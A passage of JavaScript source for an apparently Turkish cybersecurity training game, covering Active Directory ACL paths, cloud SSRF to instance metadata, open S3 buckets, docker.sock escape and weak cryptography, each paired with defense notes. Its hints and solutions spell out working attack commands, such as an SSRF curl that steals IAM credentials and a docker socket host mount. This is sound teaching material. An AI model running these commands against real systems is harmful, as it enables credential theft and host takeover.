E.file('/paylasim/hash.txt','svc_backup:'+h);
E.file('/paylasim/not.txt','Eski yedek notu: bu hash paylasimda kaldi. Kimse fark etmedi.');
E.file('/rockyou-mini.txt',ROCKYOU_MINI.join('\n'));
E.file('/beni_oku.txt','AD BRIFING\nHost: 10.0.0.10\nSizinti: /paylasim/hash.txt\nDers: kirmana GEREK YOK. Hash = anahtar.');
E.set('ad',{host:'10.0.0.10',domain:'siber.local',users:['svc_backup'],creds:{},hashes:{svc_backup:h},
execFlag:'C:\\flag.txt okundu (svc_backup, PtH):\nFlag: '+E.flag});
E.set('noise',{level:0});
}},
{id:'c14q3',title:'ACL Saldırı Yolu',diff:4,xp:300,flag:'SIBER{acl_yolu_da}',
story:'BloodHound topladın: ajan hesabından Domain Admin\'e giden bir ACL yolu var. GenericAll → ForceChangePassword → WriteDACL. Grafiği oku, yolu yürüt.',
objectives:['İlişkileri topla ve yolu gör','Zinciri doğru sırada yürüt','DA yetkisiyle flag\'i al'],
hints:['bloodhound -c All toplar; bloodhound --path yolu yazdırır. Panel: 🏢 AD Grafik.','Sıra: AJAN →(GenericAll) HELPDESK →(ForceChangePassword) SVC_SQL →(WriteDACL) DOMAIN ADMINS.','Terminal: cme smb 10.0.0.10 -u ajan -p Ajan!2026 --chain → /ad_flag.txt. Veya panelde düğümlere sırayla dokun.'],
solution:`<h4>Adım adım</h4><pre class="code">bloodhound -c All
bloodhound --path
cme smb 10.0.0.10 -u ajan -p Ajan!2026 --chain
cat /ad_flag.txt</pre>
<h4>Mantık</h4><p>Her kenar bir yetki devri: GenericAll ile HELPDESK parolası sıfırlanır; HELPDESK'in ForceChangePassword hakkı SVC_SQL'i ele verir; SVC_SQL'in WriteDACL hakkı DA grubuna kendini ekletir. Tek tek "masum" izinler, zincirde domain düşürür.</p>
<div class="co co-info"><b>SAVUNMA</b>BloodHound'u SAVUNMA için de çalıştır; tehlikeli ACL kenarlarını temizle, Tier model (admin ayrıcalığı katmanları), least privilege.</div>`,
setup(E){
E.file('/beni_oku.txt','AD BRIFING\nHost: 10.0.0.10\nHesabin: ajan / Ajan!2026\nArac: bloodhound + cme --chain veya 🏢 panel\nHedef: Domain Admin yolunu yurut.');
E.set('ad',{host:'10.0.0.10',domain:'siber.local',users:['ajan'],creds:{ajan:'Ajan!2026'},hashes:{},
execFlag:'DA yetkisiyle okundu:\nFlag: '+E.flag});
E.set('adpath',{nodes:[{id:'ajan',label:'AJAN@siber.local'},{id:'helpdesk',label:'HELPDESK'},{id:'svc_sql',label:'SVC_SQL'},{id:'da',label:'DOMAIN ADMINS'}],
edges:[['ajan','helpdesk','GenericAll'],['helpdesk','svc_sql','ForceChangePassword'],['svc_sql','da','WriteDACL']],
order:['ajan','helpdesk','svc_sql','da'],flag:E.flag});
E.set('noise',{level:0});
}}
]
});

/* ================= BÖLÜM 15: BULUT & KONTEYNER ================= */
CHAPTERS.push({
id:'c15',no:15,title:'Bulut & Konteyner',sub:'SSRF, metadata, S3, docker kaçışı',icon:'☁️',color:'var(--blue)',
brief:'Altyapı buluta taşındı; saldırı yüzeyi de taşındı. Metadata servisleri, açık kovalar, mount edilen soketler — yeni dünyanın eski hataları: yanlış yapılandırma.',
lessons:[
{id:'c15l1',title:'SSRF & Instance Metadata',html:`
<h4>SSRF nedir?</h4>
<p>Sunucuyu <b>senin yerine istek attırmak</b>. URL parametresi alan bir "önizleme/çek" özelliği, sunucunun iç ağ erişimini sana ödünç verir. Bulutta en değerli iç adres:</p>
<pre class="code">curl "http://bulut.local/cek?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/siber-role"</pre>
<p>Metadata servisi (IMDS) instance'a bağlı rolün <b>geçici kimlik bilgilerini</b> döner. Ele geçen anahtarla aws CLI doğrudan konuşur.</p>
<div class="co co-warn"><b>SAVUNMA</b>IMDSv2 (token zorunlu), URL allowlist, iç adres bloklama, rol yetkilerini daraltma. SSRF + geniş IAM rolü = bulut ele geçirme klasiği.</div>`},
{id:'c15l2',title:'Açık Kovalar & Konteyner Kaçışı',html:`
<h4>S3 yanlış yapılandırması</h4>
<p>"Public read" işaretlenen kova, anonim listelenir ve indirilir. Sızıntıların büyük kısmı exploit değil, <b>izin hatasıdır</b>.</p>
<pre class="code">aws s3 ls s3://siber-public --no-sign-request
aws s3 cp s3://siber-public/yedek/flag.txt -</pre>
<h4>docker.sock = host anahtarı</h4>
<p>Konteynerde <code>/var/run/docker.sock</code> mount edilmişse, daemon'a hükmedersin: host kökünü mount eden yeni konteyner başlat → host dosyaları okunur.</p>
<pre class="code">ls -a /var/run
docker -H unix:///var/run/docker.sock ps
docker -H unix:///var/run/docker.sock run -v /:/host alpine cat /host/root/flag.txt</pre>
<div class="co co-danger"><b>SAVUNMA</b>Soketi konteynere verme; rootless Docker, user namespace, salt-okunur kök, capability düşürme. K8s'de secret'ları RBAC ile kısıtla.</div>`}
],
quiz:[
{q:'169.254.169.254 nedir?',o:['DNS sunucusu','Bulut instance metadata servisi (geçici IAM creds)','Gateway','NTP'],a:1,w:'IMDS: rol kimlik bilgisi burada. SSRF ile okunursa bulut anahtarı ele geçer.'},
{q:'IMDSv2 SSRF\'i nasıl keser?',o:['IP gizler','PUT ile token zorunlu kılar; basit GET SSRF yetmez','Port kapatır','Şifreler'],a:1,w:'Token almadan metadata okunamaz; kör GET tabanlı SSRF etkisiz kalır.'},
{q:'Konteynerde docker.sock görünüyorsa?',o:['Normal, güvenli','Host daemon\'a hükmedip kaçış mümkün','Sadece log okunur','Konteyner kapanır'],a:1,w:'Daemon soketi = host kontrolü. -v /:/host ile kök dosya sistemi okunur.'}
],
challenges:[
{id:'c15q1',title:'Metadata SSRF',diff:3,xp:250,flag:'SIBER{imds_creds_calindi}',
story:'bulut.local bir URL "çek" özelliği sunuyor. Sunucunun iç ağına senin yerine baktır: metadata servisi rol kimlik bilgilerini fısıldayacak. Sonra o anahtarlarla yedek kovasına gir.',
objectives:['SSRF ile metadata oku','Kimlik bilgisini kaydet','Çalınan creds ile S3\'ten flag\'i al'],
hints:['curl "http://bulut.local/cek?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/siber-role" → JSON creds.','Çıktıyı kaydet: aynı komutun sonuna > /creds.json ekle. aws sts get-caller-identity --profile stolen doğrular.','aws s3 ls s3://siber-yedek --profile stolen → flag.txt. aws s3 cp s3://siber-yedek/flag.txt - --profile stolen'],
solution:`<h4>Adım adım</h4><pre class="code">curl "http://bulut.local/cek?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/siber-role" &gt; /creds.json
aws sts get-caller-identity --profile stolen
aws s3 ls s3://siber-yedek --profile stolen
aws s3 cp s3://siber-yedek/flag.txt - --profile stolen</pre>
<h4>Mantık</h4><p>SSRF sunucunun IMDS erişimini ödünç verir; IMDS rol creds döner. Geçici anahtarlar gerçek anahtar gibi çalışır — aws CLI onlarla S3 okur. Zincir: web açığı → kimlik → veri.</p>
<div class="co co-info"><b>SAVUNMA</b>IMDSv2 + hop limit 1, rol least-privilege, SSRF için URL allowlist. Capital One 2019 sızıntısı tam bu zincirdi.</div>`,
setup(E){
const creds={AccessKeyId:'ASIA5SIMULASYONORNEK',SecretAccessKey:'wJalrXUtnFEMI_SIMULASYON',SessionToken:'FwoGZX...sim',Expiration:'2026-12-17T00:00:00Z'};
E.web('http://bulut.local/',{body:'<html><body><h1>BulutOnizleme</h1><p>URL cek: /cek?url=...</p></body></html>'});
E.web('http://bulut.local/cek',req=>{
const u=String((req.query&&req.query.url)||'');
if(u.includes('169.254.169.254')&&u.includes('security-credentials'))
return {status:200,body:JSON.stringify(creds,null,1),headers:{'Content-Type':'application/json'}};
if(u.includes('169.254.169.254')) return {status:200,body:'iam/\nsecurity-credentials/\nsiber-role'};
return {status:200,body:'(onizleme) '+u+' — dis adresler simule edilmez. Ipucu: ic metadata adresi dene.'};
});
E.set('cloud',{role:'siber-role',creds,bucket:'siber-yedek',flagFile:'flag.txt',flag:E.flag,
policy:'{"Role":"siber-role","Policies":[{"Effect":"Allow","Action":"s3:*","Resource":"*"}]}  <-- ASIRI GENIS!'});
E.file('/beni_oku.txt','BULUT BRIFING\nHedef: http://bulut.local/cek?url=...\nIpucu: IMDS 169.254.169.254, rol siber-role\nArac: curl + aws (--profile stolen)');
}},
{id:'c15q2',title:'Açık Kova',diff:2,xp:200,flag:'SIBER{public_bucket_sizintisi}',
story:'Bir S3 kovası "public read" işaretlenmiş. Exploit yok, anahtar yok — sadece izin hatası. Anonim listele, yedeği indir.',
objectives:['Kovayı anonim listele','Yedek dosyasını indir','Flag\'i gönder'],
hints:['aws s3 ls s3://siber-public --no-sign-request — anonim erişim açık.','yedek/flag.txt listeleniyor. aws s3 cp s3://siber-public/yedek/flag.txt - --no-sign-request','İndirilen içerikteki flag\'i submit et.'],
solution:`<h4>Adım adım</h4><pre class="code">aws s3 ls s3://siber-public --no-sign-request
aws s3 cp s3://siber-public/yedek/flag.txt - --no-sign-request</pre>
<h4>Mantık</h4><p>Bucket policy "Principal:*" + "s3:GetObject" herkese okuma verir. --no-sign-request imzasız (anonim) istek atar. Gerçek dünyada binlerce sızıntı bu tek yanlış ayardan çıktı.</p>
<div class="co co-warn"><b>SAVUNMA</b>S3 Block Public Access (hesap seviyesi), policy denetimi, erişim logları, hassas veriyi kovada tutmama. Bulut CSPM araçları bu ayarı sürekli tarar.</div>`,
setup(E){
E.set('cloud',{publicBucket:'siber-public',publicFiles:{'yedek/flag.txt':'Yedek arsivi (public kalmis!)\nFlag: '+E.flag,'politika.json':'{"Principal":"*","Action":"s3:GetObject"}  <-- HATALI'},flag:E.flag,
policy:'Bucket policy: Principal "*" — HERKES okuyabilir.'});
E.file('/beni_oku.txt','BULUT BRIFING\nKova: s3://siber-public\nArac: aws s3 --no-sign-request\nExploit yok — izin hatasi var.');
}},
{id:'c15q3',title:'Konteyner Kaçışı',diff:4,xp:300,flag:'SIBER{docker_sock_kacisi}',
story:'Bir konteynerdesin. Ama biri daemon soketini içeri mount etmiş. Bu, host\'un anahtarını cebine koymak demek. Host kökünü mount et ve flag\'i oku.',
objectives:['Soketi keşfet','Host daemon\'a bağlan','Host kökünü mount edip flag\'i oku'],
hints:['ls -a /var/run → docker.sock var! docker (varsayılan) daemon bulamaz; -H ile soketi göster.','docker -H unix:///var/run/docker.sock ps → host konteynerleri görünür.','docker -H unix:///var/run/docker.sock run -v /:/host alpine cat /host/root/flag.txt'],
solution:`<h4>Adım adım</h4><pre class="code">ls -a /var/run
docker -H unix:///var/run/docker.sock ps
docker -H unix:///var/run/docker.sock run -v /:/host alpine cat /host/root/flag.txt</pre>
<h4>Mantık</h4><p>Soket, daemon API'sidir; API yeni konteyner başlatabilir. -v /:/host host kökünü yeni konteynere bağlar → host dosyaları okunur. Konteyner sınırı, daemon erişimiyle anlamsızlaşır.</p>
<div class="co co-danger"><b>SAVUNMA</b>Soketi asla mount etme; rootless/userns, readOnlyRootFilesystem, drop capabilities. K8s: hostPath yasakları, Pod Security Standards.</div>`,
setup(E){
E.file('/var/run/docker.sock','srw-rw---- root docker (soket)');
E.file('/beni_oku.txt','KONTEYNER BRIFING\nKonteyner icindesin. ls -a /var/run ...\nArac: docker -H unix:///var/run/docker.sock\nHedef: host /root/flag.txt');
E.set('docker',{sock:'/var/run/docker.sock',containers:[{id:'a1f3',name:'host-app',image:'nginx:1.25'},{id:'b2e4',name:'vault',image:'vault:1.15'}],hostFlag:E.flag,
kubeSecret:'apiVersion: v1\nkind: Secret\nmetadata:\n  name: vault-flag\ndata:\n  flag: '+ENC.b64e('Flag: '+E.flag)});
}}
]
});

/* ================= BÖLÜM 16: İLERİ KRİPTO ================= */
CHAPTERS.push({
id:'c16',no:16,title:'İleri Kripto',sub:'RSA, hash uzatma, nonce reuse',icon:'🧮',color:'var(--violet)',
brief:'Klasik şifreler geride kaldı. Şimdi matematik konuşacak: küçük asallı RSA, MD5 durum devamı, aynı keystream\'in iki kurbanı. Bu bölümde hesap GERÇEK.',
lessons:[
{id:'c16l1',title:'RSA Matematiği',html:`
<h4>Anahtar üretimi</h4>
<p>İki asal p,q → <code>n=p·q</code>, <code>φ=(p-1)(q-1)</code>. Açık üstel e (genelde 65537), gizli <code>d=e⁻¹ mod φ</code>. Şifre: <code>c=mᵉ mod n</code>; çöz: <code>m=cᵈ mod n</code>.</p>
<pre class="code">factor 1022117            # n'i carpanlara ayir
rsa keygen -p 1009 -q 1013 -e 65537
rsa dec -n 1022117 -d &lt;d&gt; -c cipher.txt</pre>
<div class="co co-tip"><b>MANTIK</b>Güvenlik, n'i çarpanlara ayırmanın ZORLUĞUNDADIR. Gerçek RSA 2048+ bit kullanır; küçük asallar oyuncaktır. Bu simülasyon BigInt ile gerçek modüler üs alır.</div>
<h4>Gerçek hayatta zayıf RSA</h4>
<p>Ortak asal paylaşılan anahtarlar (batch GCD), küçük e + küçük mesaj (küpkök), Wiener (küçük d). CTF klasiği: factor edilebilir n.</p>`},
{id:'c16l2',title:'Hash Uzatma & Nonce Reuse',html:`
<h4>MD5 length extension</h4>
<p>MD5 blok blok ilerler ve son durumu hash olarak yazar. <code>MD5(secret||msg)</code> biliniyorsa, secret'ı BİLMEDEN o durumdan devam edip <code>msg+glue+ek</code> için geçerli hash üretilebilir. Secret uzunluğu bilinmeli (kaba kuvvetle denenir).</p>
<pre class="code">hashpump -s &lt;hash&gt; -d "user=ajan" -a "&admin=true" -l 16</pre>
<div class="co co-warn"><b>SAVUNMA</b>MAC olarak düz hash(secret||msg) KULLANMA; HMAC kullan (iç içe iki hash, uzatma işlemez). SHA256 de uzatılabilir; SHA3/BLAKE2 etkilenmez.</div>
<h4>Nonce reuse (akış şifresi)</h4>
<p>Aynı anahtar+nonce aynı keystream'i üretir. İki mesaj aynı keystream'le şifrelenirse: <code>C1⊕C2 = M1⊕M2</code>. Bilinen bir düz metin diğerini açar (crib dragging).</p>
<pre class="code">xor2 -c1 c1.hex -c2 c2.hex -m bilinen.txt</pre>
<h4>ECB pengueni</h4>
<p>ECB aynı bloğu aynı şifreler → desen sızar. Kripto Lab panelinde pengueni gör. Çözüm: CBC/GCM + benzersiz IV/nonce.</p>`}
],
quiz:[
{q:'RSA\'da n küçük asallardan üretilirse?',o:['Güvenli','factor edilir → φ → d → mesaj okunur','Sadece e lazım','Hash kırılır'],a:1,w:'Çarpanlara ayırma kolaylaşınca özel anahtar türetilir. Gerçek RSA 2048+ bit.'},
{q:'MD5(secret||msg) uzatma saldırısında ne BİLİNMELİ?',o:['Secret','Secret uzunluğu + msg + hash','Anahtarın tamamı','Hiçbiri'],a:1,w:'Durum devamı için hash, msg ve secret uzunluğu yeter; secret gerekmez. HMAC bağışık.'},
{q:'Aynı nonce iki mesajda kullanılırsa?',o:['Güvenli','C1⊕C2 = M1⊕M2; bilinen metin diğerini açar','Hash çakışır','Anahtar sıfırlanır'],a:1,w:'Keystream tekrarları akış şifresinin ölümüdür. Nonce asla tekrarlanmaz.'}
],
challenges:[
{id:'c16q1',title:'Küçük Asal RSA',diff:3,xp:250,flag:'SIBER{rsa_kucuk_asal}',
story:'Bir RSA anahtarı ele geçti — ama n şüpheli derecede küçük. Geliştirici "eğitim için" küçük asal seçmiş. factor ile kır, d üret, mesajı çöz. Matematik gerçek.',
objectives:['n\'i çarpanlara ayır','Özel anahtar d\'yi üret','Şifreli mesajı çöz ve flag\'i gönder'],
hints:['cat params.txt → n ve e. factor <n> → p ve q (küçük asallar).','rsa keygen -p <p> -q <q> -e <e> → d hesaplanır (gerçek modüler ters).','rsa dec -n <n> -d <d> -c cipher.txt → flag. submit et.'],
solution:`<h4>Adım adım</h4><pre class="code">cat params.txt
factor 1022117
rsa keygen -p 1009 -q 1013 -e 65537
rsa dec -n 1022117 -d &lt;d&gt; -c cipher.txt</pre>
<h4>Mantık</h4><p>n=1009·1013. φ=1008·1012. d=65537⁻¹ mod φ (genişletilmiş Öklid). Her şifreli sayı cᵈ mod n ile bayta döner; baytlar flag metnini verir. Simülasyon BigInt kullanır — hesap gerçek.</p>
<div class="co co-info"><b>GERÇEK HAYAT</b>2048-bit RSA factor edilemez (klasik bilgisayarla). Zayıf RNG ile ortak asal üreten anahtarlar batch-GCD ile kırıldı (2012 taraması). Anahtar üretimi ciddi iştir.</div>`,
setup(E){
const p=1009n,q=1013n,e=65537n,n=p*q;
const cipher=window.__rsaEnc(E.flag,n,e);
E.file('/params.txt','RSA PARAMETRELERI\nn = '+n.toString()+'\ne = '+e.toString()+'\nNot: gelistirici "kucuk asal yeterli" demis.');
E.file('/cipher.txt',cipher.join(' '));
E.set('rsa',{n:n.toString(),e:e.toString(),p:p.toString(),q:q.toString()});
E.file('/beni_oku.txt','KRIPTO BRIFING\nparams.txt + cipher.txt\nArac: factor / rsa\nIpucu: n kucuk — factor edilebilir.');
}},
{id:'c16q2',title:'İki Mesaj, Tek Keystream',diff:3,xp:250,flag:'SIBER{nonce_reuse_acildi}',
story:'Akış şifresi iki mesajı AYNI nonce ile şifrelemiş. Biri bilinen bir kalıp metin, diğeri flag. C1⊕C2 = M1⊕M2 — bilinen metin diğerini açar.',
objectives:['İki şifreli metni ve bilinen düz metni incele','Crib dragging uygula','Flag\'i gönder'],
hints:['cat bilinen.txt — kalıp metin (flag ile aynı uzunlukta). c1.hex flag, c2.hex kalıp.','xor2 -c1 c1.hex -c2 c2.hex -m bilinen.txt → M1 = C1⊕C2⊕M2.','Çıkan flag\'i submit et. Panel: 🧮 Kripto Lab > Nonce.'],
solution:`<h4>Adım adım</h4><pre class="code">cat bilinen.txt
xor2 -c1 c1.hex -c2 c2.hex -m bilinen.txt</pre>
<h4>Mantık</h4><p>C1=M1⊕K, C2=M2⊕K. C1⊕C2=M1⊕M2 (K yok olur). M2 biliniyorsa M1=(C1⊕C2)⊕M2. XOR'un kendi-ters özelliği burada iki kez çalışır. Nonce tekrarı akış şifresini tamamen çökertir.</p>
<div class="co co-warn"><b>SAVUNMA</b>Nonce benzersizliği (sayaç/rastgele + kayıt), AES-GCM'de nonce reuse felakettir (anahtar sızıntısına kadar gider). Anahtar+nonce çifti asla tekrarlanmaz.</div>`,
setup(E){
const flag=E.flag; const len=[...flag].length;
let known='SIBER{kalip_metin_biliniyor}'; while([...known].length<len) known+='!'; known=[...known].slice(0,len).join('');
const ks=Array.from({length:len},()=>Math.floor(Math.random()*256));
const xb=s=>[...TE.encode(s)].map((b,i)=>(b^ks[i]).toString(16).padStart(2,'0')).join('');
E.file('/c1.hex',xb(flag)); E.file('/c2.hex',xb(known)); E.file('/bilinen.txt',known);
E.set('nonce',{c1:xb(flag),c2:xb(known),known});
E.file('/beni_oku.txt','KRIPTO BRIFING\nc1.hex (flag) + c2.hex (kalip) ayni keystream.\nbilinen.txt = M2. Arac: xor2');
}},
{id:'c16q3',title:'Hash Uzatma',diff:4,xp:300,flag:'SIBER{hash_uzatma_ustasi}',
story:'Panel imzayı MD5(secret||msg) ile doğruluyor. Secret 16 bayt, msg ve hash elinde. Secret\'ı bilmeden mesajın SONUNA "&admin=true" ekle ve geçerli imza üret. MD5 durum devamı — gerçek hesap.',
objectives:['Bilinen hash/msg/uzunluğu oku','hashpump ile uzatılmış imza üret','Paneli uzatılmış istekle kandır ve flag\'i al'],
hints:['cat imza.txt → hash, msg="user=ajan", secret uzunlugu 16. hashpump -s <hash> -d "user=ajan" -a "&admin=true" -l 16','hashpump /hashpump_out.txt dosyasına hazır curl satırı yazar (glue padding URL-kodlu).','cat /hashpump_out.txt içindeki curl komutunu AYNEN çalıştır → flag.'],
solution:`<h4>Adım adım</h4><pre class="code">cat imza.txt
hashpump -s &lt;hash&gt; -d "user=ajan" -a "&admin=true" -l 16
cat /hashpump_out.txt
# dosyadaki curl satirini calistir</pre>
<h4>Mantık</h4><p>MD5 son durumu = bilinen hash. Orijinal mesajın glue padding'i (0x80 + sıfırlar + uzunluk) eklenir, ardından "&admin=true" o durumdan devamla hash'lenir. Toplam uzunluk secret+msg+glue+ek olarak yazılır. Sunucu aynı hesabı yapar → imza geçer. Secret hiç bilinmedi.</p>
<div class="co co-info"><b>SAVUNMA</b>HMAC(secret,msg) kullan: iç içe hash uzatmayı keser. Veya SHA3/BLAKE2. Düz hash(secret||msg) MAC değildir — bu görev bunun kanıtı.</div>`,
setup(E){
const secret='GizliAnahtar2026', msg='user=ajan';
const h=CRYPTO.md5(secret+msg);
E.file('/imza.txt','PANEL IMZA BILGISI\nhash = '+h+'\nmsg = user=ajan\nsecret uzunlugu = 16 bayt\nHedef: mesaja &admin=true eklet, gecerli imza uret.');
E.web('http://hedef.local/',{body:'<html><body><h1>ImzaliPanel</h1><p>/panel?msg=...&hash=... — MD5(secret||msg) dogrular.</p></body></html>'});
E.web('http://hedef.local/panel',req=>{
const q=req.query||{}; const m=String(q.msg||''), hh=String(q.hash||'').toLowerCase();
const ext=window.__md5ext(h,16+msg.length,'&admin=true');
if(hh===ext.hash&&m.includes('user=ajan')&&m.includes('&admin=true'))
return {status:200,body:'Imza gecerli (uzatma!). admin=true islendi.\nFlag: '+E.flag};
return {status:403,body:'403 — imza dogrulanamadi. MD5(secret||msg) bekleniyor.\nIpucu: hashpump ile durum devamı; glue padding URL-kodlu olmali.'};
});
E.file('/beni_oku.txt','KRIPTO BRIFING\nimza.txt: hash + msg + secret uzunlugu\nArac: hashpump\nHedef: /panel?msg=...&hash=...');
}}
]
});

/* ---- etiket / rehber / savunma kayıtları ---- */
Object.assign(TAGS,{
c13q1:['terminal','forensics'],c13q2:['ag','forensics'],c13q3:['ag','forensics','blue'],
c14q1:['red','ag','ad'],c14q2:['red','ad'],c14q3:['red','ad'],
c15q1:['web','red','cloud'],c15q2:['cloud','web'],c15q3:['red','cloud'],
c16q1:['kripto'],c16q2:['kripto'],c16q3:['kripto','web']
});
Object.assign(GUIDE,{
c13q1:['İmaj orijinal kanıttır; üzerinde çalışırız, değiştirmeyiz. fls kayıtları okur.','* silinen demek. inode numarası içeriğin adresidir.','icat inode içeriğini getirir; kurtarılan dosya diske de yazılır.'],
c13q2:['Süreç adlarını HARF HARF oku: svch0st ≠ svchost.','Aynı PID netscan\'de dış C2\'ye bağlıysa iki kanıt birleşir.','filescan nesneyi bulur, dumpfiles bellekten diske döker.'],
c13q3:['Karışık logda desen kaybolur; önce kronoloji kur.','Evreleri etiketle: ACCESS → PRIVESC → COLLECT → EXFIL.','EXFIL anı hem etkiyi hem IOC\'u verir; ayrıntıda flag.'],
c14q1:['Önce kullanıcı doğrula (kerbrute), sonra bilet iste.','TGS istemek meşru trafik; kırma çevrimdışı — sessiz yol.','Kırılan servis parolasıyla -x komut çalıştır.'],
c14q2:['Hash türünü tanı (hashid): 32 hex NTLM olabilir.','Sözlükte yoksa kırma — hash zaten anahtar (PtH).','-H ile hash ver, -p değil.'],
c14q3:['ACL bir grafiktir; kenarlar yetki devri.','GenericAll→ForceChangePassword→WriteDACL zinciri DA\'ya gider.','Panelde sırayla dokun veya cme --chain yürüt.'],
c15q1:['URL çeken özellik = SSRF adayı; iç adresi sunucuya okut.','IMDS rol creds döner; > ile dosyaya kaydet.','aws --profile stolen çalınan creds ile konuşur.'],
c15q2:['Public read kovası anonim listelenir.','--no-sign-request imzasız istek demek.','İndirilen yedekte flag; izin hatası exploit değildir.'],
c15q3:['Konteyner sınırı soketle delinir; ls -a /var/run.','Daemon API yeni konteyner başlatabilir.','-v /:/host host kökünü bağlar; cat /host/root/flag.txt.'],
c16q1:['n küçükse factor edilir; güvenlik çarpan zorluğundadır.','φ=(p-1)(q-1); d=e⁻¹ mod φ (Öklid).','cᵈ mod n bayta döner; baytlar metni verir.'],
c16q2:['Aynı keystream iki mesajda: C1⊕C2 = M1⊕M2.','Bilinen M2 ile M1 = (C1⊕C2)⊕M2.','xor2 -m bilinen dosya; crib dragging budur.'],
c16q3:['MD5 son durumu hash\'tir; oradan devam edilebilir.','Glue padding + ek veri; toplam uzunluk doğru yazılmalı.','Çıkan curl satırını AYNEN kullan; glue URL-kodlu.']
});
Object.assign(DEFENSE,{
c13q1:{q:'Silinen verinin gerçekten gitmesi için?',o:['Dosya adını değiştirmek','Güvenli silme (üzerine yazma) + SSD TRIM + tam disk şifreleme','Geri dönüşüm kutusu','Dosyayı gizlemek'],a:1,w:'Üzerine yazma/TRIM baytları yok eder; şifreleme anahtar yokken veriyi anlamsız kılar. Ad değiştirmek hiçbir şey silmez.'},
c13q2:{q:'Bellekte zararlı kalıntısını azaltan savunma?',o:['RAM büyütmek','EDR + Credential Guard + bellek şifreleme (TME) + hızlı müdahale','Disk temizliği','Ekran kilidi'],a:1,w:'EDR davranış yakalar, Credential Guard LSASS\'ı izole eder; müdahalede bellek dökümü ilk adımdır.'},
c13q3:{q:'Log kronolojisini güvenilir kılan?',o:['Logları silmek','NTP senkronu + değiştirilemez (WORM) log + merkezi SIEM','Saatleri elle ayarlamak','Log seviyesini düşürmek'],a:1,w:'Zaman senkronu ve append-only saklama kronolojiyi kanıt değeriyle korur.'},
c14q1:{q:'Kerberoasting\'e karşı en güçlü önlem?',o:['SPN silmek','gMSA + 25+ rastgele servis parolası + AES biletleri','Port kapatmak','Kullanıcı eğitimi'],a:1,w:'gMSA parolayı yönetir/uzatır; AES kırma maliyeti katlar. SPN servisi bozar, çözüm değil.'},
c14q2:{q:'Pass-the-Hash\'i kesen kontrol?',o:['Parola uzatmak','Credential Guard + LAPS + NTLM kısıtlama/Kerberos + SMB imzalama','Hash gizlemek','Port değiştirmek'],a:1,w:'Hash bellekten çalınamaz (CG), yerel admin parolaları benzersiz (LAPS), NTLM kapatılırsa PtH yüzeyi daralır.'},
c14q3:{q:'ACL saldırı yollarını kapatma?',o:['BloodHound silmek','Tehlikeli ACL kenarlarını temizle + Tier model + least privilege','Herkesi admin yapmak','Grup adlarını değiştirmek'],a:1,w:'BloodHound savunmada da kullanılır; GenericAll/WriteDACL kenarları kaldırılır, ayrıcalık katmanlanır.'},
c15q1:{q:'SSRF+IMDS zincirini kıran?',o:['URL uzunluğu limiti','IMDSv2 + hop limit 1 + URL allowlist + dar IAM rolü','Port gizlemek','WAF tek başına'],a:1,w:'IMDSv2 token zorunlu kılar; allowlist iç adresi keser; dar rol sızıntı etkisini sınırlar.'},
c15q2:{q:'Public bucket sızıntısını önleme?',o:['Kova adını gizlemek','Block Public Access + policy denetimi + CSPM + hassas veriyi kovada tutmama','Dosya şifreleyip anahtarı yanına koymak','Versiyonlama'],a:1,w:'Hesap seviyesi public blok + sürekli policy taraması izin hatasını kökten keser.'},
c15q3:{q:'docker.sock kaçışını engelleme?',o:['Soketi yeniden adlandırmak','Soketi mount etmeme + rootless/userns + Pod Security Standards','Konteyneri büyütmek','İmaj güncellemek tek başına'],a:1,w:'Daemon erişimi verilmezse kaçış yolu kapanır; rootless ve kısıtlı pod politikaları derinlemesine savunma.'},
c16q1:{q:'RSA anahtar üretiminde doğru pratik?',o:['Küçük asal yeterli','2048+ bit, güvenilir RNG, ortak asal kontrolü (batch GCD)','e=1','n gizli tutmak'],a:1,w:'Büyük modül + kaliteli rastgelelik + ortak asal taraması zayıf anahtarları eler.'},
c16q2:{q:'Nonce reuse\'u önleme?',o:['Nonce kısaltmak','Sayaç/benzersiz nonce yönetimi + AES-GCM nonce kaydı + anahtar rotasyonu','Aynı nonce hız için','IV gizlemek'],a:1,w:'Nonce benzersizliği akış şifresinin temel şartıdır; tekrar keystream çökertir.'},
c16q3:{q:'Hash uzatmaya bağışık MAC?',o:['MD5(secret||msg)','HMAC veya SHA3/BLAKE2 tabanlı MAC','SHA1(secret||msg)','Base64'],a:1,w:'HMAC iç içe hash yapısıyla uzatmayı keser; düz hash(secret||msg) uzatılabilir.'}
});
